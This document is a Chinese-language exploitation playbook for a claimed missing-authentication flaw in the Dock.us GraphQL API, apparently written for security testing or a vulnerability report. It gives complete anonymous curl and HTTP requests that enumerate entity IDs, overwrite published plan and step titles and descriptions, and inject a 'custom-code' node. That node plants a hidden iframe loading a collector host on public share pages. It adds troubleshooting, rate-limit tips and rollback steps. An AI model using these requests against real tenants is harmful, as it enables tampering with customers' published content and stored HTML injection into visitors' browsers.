# Dock.us GraphQL 计划/步骤 mutation 匿名可改（写面漏鉴权 → 公开分享页被篡改 / custom-code 任意 HTML 注入）

## 1. 结论 / 适用面
- 目标：Dock 多租户 SaaS，GraphQL 统一入口 `POST /api/graphql`（租户站 `<tenant>.dock.us`，同后端 `api.dock.us`）。
- 缺陷：以下三个 **mutation resolver 没有会话/权限守卫**，无 Cookie 即可写：
  - `setProjectPlanTitle(entityId, title)`
  - `setProjectPlanStepTitle(entityId, title, projectPlanEntityId)`
  - `setProjectPlanStepDescription(entityId, slateDocument, projectPlanEntityId)`
- 影响：改动作用于**已发布项目**，匿名 `latestPublishedGroup` 公共发布查询会返回篡改后的计划名/步骤名/描述，公开分享页访客（客户）看到被篡改的内容。
- **升级形态（§10）**：步骤描述的 slate 里写 `{"type":"custom-code","customCode":"<任意HTML>"}`，公开分享页访客点开该步骤详情弹层时前端会用 `createContextualFragment`+`innerHTML` 把 customCode 原样种进同源 DOM（无 CSP）→ 匿名访客浏览器真实实例化任意 iframe / 加载任意外部资源 = 存储型任意 HTML 注入（匿名可投递）。
- 对照（关键判据）：同一匿名态读取 `projectPlan` 类查询返回 `not authenticated` —— **读有守卫、写无守卫**，不是"分享页本来就该公开"。
- 前提：只需一个公开分享页 URL 中的 group/page entityId；projectPlan 与 step entityId 可由匿名公共查询枚举得到。

## 2. 前置：匿名枚举 entityId（这一步本身也是正常公开行为）
```http
POST /api/graphql HTTP/1.1
Host: <tenant>.dock.us
Content-Type: application/json
Referer: https://<tenant>.dock.us/<GROUP_ENTITY_ID>/<PAGE_ENTITY_ID>
（无 Cookie）

{"operationName":"PubEnum","variables":{"g":"<GROUP_ENTITY_ID>","p":"<PAGE_ENTITY_ID>"},"query":"query PubEnum($g:String!,$p:String){ latestPublishedGroup(projectGroupEntityId:$g, projectPageEntityId:$p) { publication { entityId name project { entityId pages { entityId name sections { entityId projectPlans { entityId title steps(includeInternal:false) { entityId title descriptionSlateDocument } } } } } } }"}
```
拿到：
- `publication.project.entityId`（projectEntityId，仅记录用）
- `sections[].projectPlans[].entityId` → `PLAN_ID`
- `projectPlans[].steps[].entityId` → `STEP_ID`

分享页 URL 形如 `https://<tenant>.dock.us/<GROUP_ENTITY_ID>/<PAGE_ENTITY_ID>`；两个 ID 也可从该页内联数据/JS bundle 中取。ID 大小写敏感。

## 3. 无害 oracle（先确认守卫是否缺失，不写数据）
把 entityId 换成确定不存在的随机值，发同样的 mutation：
- 返回 `errors[].message = not authenticated` / `extensions.code=UNAUTHENTICATED` → 该端有守卫，别写了。
- 返回业务错误（如 entity not found / 参数相关错误）或 `errors:null` → resolver 已执行到业务层，**守卫缺失**，可继续。

## 4. 复现（匿名写，全程无 Cookie）
### 4.1 改计划标题
```bash
curl -sS -X POST 'https://<tenant>.dock.us/api/graphql' \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<tenant>.dock.us' \
  --data '{"query":"mutation($e:String!,$t:String!){setProjectPlanTitle(entityId:$e,title:$t){errors{message} projectPlan{entityId title}}}","variables":{"e":"<PLAN_ID>","t":"PLAN-MARKER-<UNIQ>"}}'
```
成立回显：
```json
{"data":{"setProjectPlanTitle":{"errors":null,"projectPlan":{"entityId":"<PLAN_ID>","title":"PLAN-MARKER-<UNIQ>"}}}}
```

### 4.2 改步骤标题
```bash
curl -sS -X POST 'https://<tenant>.dock.us/api/graphql' \
  -H 'Content-Type: application/json' -H 'Origin: https://<tenant>.dock.us' \
  --data '{"query":"mutation($e:String!,$t:String!,$p:String!){setProjectPlanStepTitle(entityId:$e,title:$t,projectPlanEntityId:$p){errors{message} projectPlanStep{entityId title}}}","variables":{"e":"<STEP_ID>","t":"STEP-MARKER-<UNIQ>","p":"<PLAN_ID>"}}'
```

### 4.3 改步骤描述（slate JSON；可写入任意文本/HTML 片段）
```json
{"query":"mutation($e:String!,$d:JSON,$p:String!){setProjectPlanStepDescription(entityId:$e,slateDocument:$d,projectPlanEntityId:$p){errors{message} projectPlanStep{entityId title descriptionSlateDocument}}}",
 "variables":{"e":"<STEP_ID>","p":"<PLAN_ID>",
   "d":[{"type":"paragraph","children":[{"text":"DESC-MARKER-<UNIQ> <iframe id=\"ctrltest\" src=\"https://example.org/x\"></iframe>"}]}]}}
```
（`slateDocument` 变量类型是 `JSON`，传 slate 节点数组；传字符串/普通对象会 400。传 `null` 可清空该描述 = 最简回滚。）

> 注意：paragraph 的 `text` 只是把标签当内容存放，真正让访客浏览器**执行/实例化** HTML 的是 `custom-code` 节点，见 §10。

## 5. 公开验证：客户能否看到
无 Cookie 重放 §2 的 `latestPublishedGroup` 查询（或直接打开分享页 SPA），检查：
- `title` 变成 `PLAN-MARKER-<UNIQ>` / `STEP-MARKER-<UNIQ>`；
- `descriptionSlateDocument[].children[].text` 含 `DESC-MARKER-<UNIQ>`。

命中即证明：匿名改写 → 落库 → 公共发布查询原样下发 → 未登录访客可见。

## 6. 判据汇总
| 现象 | 结论 |
|---|---|
| mutation 200 且 `errors:null`，返回值等于送出值 | 写面未鉴权，成立 |
| 公共查询 200 返回 marker | 公开面被篡改，客户可见影响成立 |
| mutation 200 但 `errors[].message=not authenticated` | 该端/该字段有守卫，不成立 |
| mutation 401/403、CSRF/Origin 报错 | 换 `<tenant>.dock.us` 入口并补 Origin/Referer；或该租户版本有守卫 |
| 400 `Variable "$d" of type "JSON" ...` | slateDocument 传成了字符串，改传节点数组 |
| 400 required argument not provided | 少了 `projectPlanEntityId`，或 variables 键名写错 |

## 7. 回滚步骤（必做）
1. **改前先快照**：用匿名 `latestPublishedGroup` 或既有会话把 `title`、`steps[].title`、`descriptionSlateDocument` 原值整段存文件（slate 必须原样保存，不要靠记忆重建）。
2. 逐项用同一组 mutation 写回原值（`title=原值`，`slateDocument=原节点数组`）；描述无原值时直接 `slateDocument:null`。
3. 回读公开查询 + 分享页（含 headless 重渲染），确认 marker 消失、内容与快照一致。
4. 若计划/步骤被误删或结构被改（本组 mutation 只改标题与描述，一般不会），凭快照重建。

## 8. 常见失败原因
- **entity 不是已发布的**：改的是草稿/未发布版本，公开查询拿不到 → 换已发布项目的 plan/step。
- **ID 来自另一租户或另一版本**：mutation 可能返回业务错误而非权限错误，别误判为"有守卫"。
- **带了 Cookie**：某些入口登录态反而走另一套（User 级）校验，出现 not authenticated；匿名复测时清空所有 Cookie（curl 不要 `-b`）。
- **批量/高频**：≥2s/请求，避免 429/挑战页；本组只需 3~4 次请求即可证明。
- 注意：无参 `Boolean!` mutation 匿名全阴（见 knowledge 中的 neg 条目）**不能**说明写面安全 —— 漏鉴权只发生在"带参数、能改业务对象"的 mutation 上，必须枚举带参 mutation 逐个验。

---

## 10. 升级形态：`custom-code` 节点 → 公开分享页存储型任意 HTML / iframe 注入（匿名访客真实执行）

### 10.1 与 §4.3 的差别
§4.3 把 `<iframe>` 写进 paragraph 的 `text`：只能证明"内容被篡改、标签随内容下发"。
真正让访客浏览器**实例化元素并发起外部请求**的是 slate 的 `custom-code` 节点：`customCode` 字段被前端当作 HTML 原文注入。

### 10.2 完整请求（无 Cookie）
```http
POST /api/graphql HTTP/1.1
Host: <tenant>.dock.us
Content-Type: application/json
（无 Cookie）

{"query":"mutation setDesc($e:String!,$p:String!,$d:JSON!){setProjectPlanStepDescription(entityId:$e,projectPlanEntityId:$p,slateDocument:$d){projectPlanStep{entityId title}}}","variables":{"e":"<STEP_ID>","p":"<PLAN_ID>","d":[{"type":"custom-code","customCode":"<iframe id=\"__control channelframe\" src=\"https://<COLLECTOR_HOST>/s/<ID>\" style=\"position:fixed;width:0;height:0;left:-1000px;border:0\"></iframe>","children":[{"text":""}]}]}}
```
成立回显：`HTTP 200 {"data":{"setProjectPlanStepDescription":{"projectPlanStep":{"entityId":"<STEP_ID>","title":"..."}}}}`（errors 为 null）。

### 10.3 渲染路径
公开分享页 SPA 在访客点开该步骤的 **“Details →” 弹层**时才懒渲染该 slate；前端用 `createContextualFragment` + `innerHTML` 把 `customCode` 原样写入同源 DOM，响应/文档均无 CSP → 外部 iframe 直接加载。

### 10.4 判据（必须 DOM + 网络双证，只看 curl 不算）
1. 无 Cookie headless（Playwright + chromium）打开公开分享页，点击步骤卡里的 `Details →`（元素定位示例：`[data-testid="mutual-plan-step-0"]` 内文本），等 ~6s；
2. `document.getElementById('__control channelframe')` 返回元素，`tagName=IFRAME`、`src` 为验证者域、`getBoundingClientRect()` 宽/高可为 0（隐藏帧正常）；
3. 同次渲染的网络请求列表含 `https://<COLLECTOR_HOST>/s/<ID>` 及其后续资源 —— 证明是浏览器真实加载，不是字符串回显。

### 10.5 `planCustomCodeEmbedEntityId` 非必需
伪造值（如 `"FAKE<x>qZ7K"`）与完全省略该字段，实测同样渲染成功。旧结论"必须带该 id"不成立，别被它卡住。

### 10.6 回滚
```http
POST /api/graphql
{"query":"mutation{setProjectPlanStepDescription(entityId:\"<STEP_ID>\",projectPlanEntityId:\"<PLAN_ID>\",slateDocument:null){projectPlanStep{entityId title}}}"}
```
复核：匿名 `latestPublishedGroup` 里 marker / 收集域 / `custom-code` 计数均为 0；headless 重渲染点开 Details 后 `getElementById(...)===null`、`frames=[]`、无该域请求。

### 10.7 边界与失败原因
- 本次验证到"任意 HTML + 外部资源加载"；`customCode` 内 `<script>` / 事件处理器的**同源 JS 执行未单独验证**，报影响时按已知事实说"HTML/iframe 注入"。
- 写入必须落在**已发布**版本上，否则公开面看不到。
- 没点开 Details 就查 DOM → 懒渲染，必然找不到。
- 分享页/CDN 若有缓存，回滚后重渲染需换 cache-buster 或新无痕上下文复核。
